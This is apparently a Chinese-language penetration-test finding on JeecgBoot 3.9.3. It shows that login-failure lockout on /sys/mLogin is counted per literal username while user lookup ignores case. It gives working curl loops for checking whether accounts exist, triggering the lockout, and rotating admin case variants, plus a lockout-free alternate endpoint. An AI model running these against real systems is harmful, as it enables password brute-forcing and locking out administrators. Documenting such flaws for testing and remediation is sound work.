# JeecgBoot 登录失败计数按用户名字面串分桶 → 锁定可绕过

## 0. 结论

JeecgBoot 3.9.3 的 `/jeecgboot/sys/mLogin`（免验证码登录叶）对同一用户名的失败次数达到阈值后
返回「该用户登录失败次数过多，请于10分钟后再次登录！」。但这个**失败计数按 username 的字面串
分桶**（大小写严格、尾随空格单独成桶），而**用户查找是大小写不敏感的**。

结果：
- 用大小写变体轮换，每个桶只用 ≤5 发，就能对同一个管理员账号做**无限次**凭据强度验证；
- 反过来，对字面 `admin` 连发 6 次即可把唯一管理员锁 10 分钟（可控 DoS）。

> 本条不主张已经猜出正确口令。实测口径是「30/30 全 105B（口令错）、零 149B、零 429」，
> 证明的是**通道无阻力**，不是凭据已命中。

## 1. 前置条件

- JeecgBoot 3.x（本例 3.9.3），真实 API 前缀 `/jeecgboot`（从 `/_app.config.js` 的
  `VITE_GLOB_API_URL` 取；猜 `/jeecg-boot` 会命中 SPA 兜底）。
- 零账号 / 零 Cookie。
- `curl -sk --noproxy '*'` 直连；串行 ≥1.5s。
- 已确认登录叶免验证码（同站 `/sys/login` 会报「验证码无效」，`/sys/mLogin` 不会）。
- 合规红线：同一字面串最多 5 发；发现 149B 立即换桶；不要打满桶做 DoS 验证。

## 2. 三档响应基线（判据的地基）

| 响应体积 | 文案 | 含义 |
|---|---|---|
| 105B | 用户名或密码错误 | 账号存在、口令错（**正常桶**） |
| 111B | 该用户不存在，请注册 | 账号不存在 |
| 149B | 该用户登录失败次数过多，请于10分钟后再次登录！ | **该桶已锁定** |

必须先跑出 105B 与 149B 两档，才能判断"变体打到的是哪个桶"。

## 3. 复现步骤

### 3.1 证明"账号存在且查找大小写不敏感"

```bash
H='https://<host>'; P='/jeecgboot'
for u in admin Admin ADMIN "admin%20"; do
  printf '%-10s ' "$u"
  curl -sk --noproxy '*' "$H$P/sys/user/checkOnlyUser?username=$u"; echo
done
# 期望全部：{"code":0,"message":"用户账号已存在","result":true}
# 注意口径：本实例 success:false 才是"已存在"；success:true 表示"可用/不存在"
```

### 3.2 打满小写桶，确认锁定生效

```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -o /dev/null -w "try$i %{size_download}\n" \
    -X POST "$H$P/sys/mLogin" -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"Wrong1"}'
  sleep 1.6
done
# 期望：try1–try5 → 105；try6 → 149
```

### 3.3 同刻变体对照（决定性一步）

```bash
for u in admin Admin ADMIN aDmin; do
  printf '%-8s ' "$u"
  curl -sk --noproxy '*' -o /dev/null -w '%{size_download}\n' \
    -X POST "$H$P/sys/mLogin" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$u\",\"password\":\"Wrong1\"}"
  sleep 1.6
done
# 本例实测：admin→149、Admin→149、ADMIN→105、aDmin→105
# 解读：Admin 与 admin 同桶（首字母大写被归一），ADMIN/aDmin 是独立桶 ⇒ 桶键 = 用户名字面串
```

### 3.4 变体池轮换（利用）

每桶 ≤5 发，池子示例（14 个变体 × 5 = 70 发口径）：

```
admiN aDMin aDmIn aDmiN adMIn adMiN admIN AdmIN aDMIn adMIN AdMIN ADmIn ADmiN AdMiN
```

尾随空格也是独立桶：`'admin '`、`'admin  '`（实测 105B 且不落 `admin` 桶）。
**前导空格 `' admin'` 会回 111B（不存在），不能用。**

## 4. 判据表

| 观测 | 结论 |
|---|---|
| 变体在 admin 已 149B 时仍回 105B | 分桶绕过成立 |
| 所有变体都回 149B | 服务端做了用户名归一化，本打法不成立 |
| 变体回 111B | 该变体在用户表查不到（说明归一化不一致），换变体 |
| 出现 429 或新验证码 | 存在 IP/全局维度限速，结论降级 |
| 30 发后仍无 429/锁定 | 零频控 + 分桶绕过双成立 |

## 5. 失败常见原因

1. **没先打满桶**就试变体 → 分不清 105B 是"新桶"还是"锁没生效"。
2. 用了前导空格变体 → 111B，误判为"账号不存在"。
3. 走平台 mitm 代理 → 响应被改写/串号，体积判据失真。
4. 把 `checkOnlyUser` 的 `success` 字段方向记反（本实例 `success:false` + `message` 才是已存在）。
5. 并发发送 → 计数竞态，桶边界不可复现；必须串行。

## 6. 边界与未证实线索

- **不主张已取得口令**：本轮 30 发全 105B，未命中。
- **可控 DoS 副作用**：对 `admin` 连发 6 次即锁 10 分钟，实测 T+0s 与 T+481s 仍 149B。
  这条只做一次基线，不要反复触发（会影响真实运维）。
- **旁路登录叶**：`/advert/custom/counterLogin` 对 `admin` 恒 105B，**完全不读该锁**，
  可作为不受锁定约束的验证通道（该叶自身另见 `jeecgboot-advert-counterlogin-no-captcha-username-oracle`）。
- **未证实线索（不要当弹药用）**：同族 finding 曾提出 `/sys/getQrcodeToken?qrcodeId=`
  属于 Shiro anon 名单，且 qrcodeId 为雪花 ID（高 41bit 疑似服务器毫秒时间戳、低 22bit 疑似固定），
  理论上可离线推算候选并轮询读取扫码会话。该线索**没有对应的实测证据**（该 finding 的结构化复现
  实际跑的是上面的 mLogin 锁定分桶），因此本条不为它背书；如要采用必须另行取证
  （构造/推算 qrcodeId → 观察 token 是否随扫码推进 → 确认能否换出可用会话）。

## 7. 检索词

JeecgBoot、3.9.3、mLogin、账号锁定、失败计数、分桶、大小写变体、尾随空格、business-logic、
锁定绕过、无限爆破、DoS、checkOnlyUser、getQrcodeToken、雪花 ID